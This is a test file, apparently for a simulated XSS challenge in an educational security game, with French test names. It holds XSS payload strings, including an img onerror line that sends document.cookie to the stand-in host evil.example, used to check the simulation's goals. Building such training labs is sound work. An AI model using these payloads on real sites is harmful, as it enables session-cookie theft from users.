import { xssEngine } from '@/lib/engines/xss';
import { startSession } from '../../test-utils/engine';

describe('xssEngine', () => {
  it('reflète une recherche anodine sans exécuter de script', () => {
    const s = startSession(xssEngine);
    expect(s.text('search tutoriel router')).toContain('aucun script exécuté');
    expect(s.goals.size).toBe(0);
  });

  it.each(['<script>alert(1)</script>', '<img src=x onerror=alert(1)>', '<body onload=x()>'])(
    'exécute le JavaScript de %s',
    (payload) => {
      const s = startSession(xssEngine);
      s.run(`search ${payload}`);
      expect(s.goals).toEqual(new Set(['xss-alert']));
      expect(s.solved).toBe(false);
    },
  );

  it('exfiltre le cookie vers un domaine externe', () => {
    const s = startSession(xssEngine);
    const res = s.run(`search <img src=x onerror="fetch('https://evil.example/?c='+document.cookie)">`);
    expect(res.solved).toBe(true);
    expect(s.goals).toEqual(new Set(['xss-alert', 'xss-steal']));
  });

  it('ne valide pas l’exfiltration sans URL externe', () => {
    const res = startSession(xssEngine).run('search <script>console.log(document.cookie)</script>');
    expect(res.solved).toBe(false);
  });

  it('rejette une autre commande', () => {
    expect(startSession(xssEngine).text('find x')).toContain('Commande inconnue');
  });
});
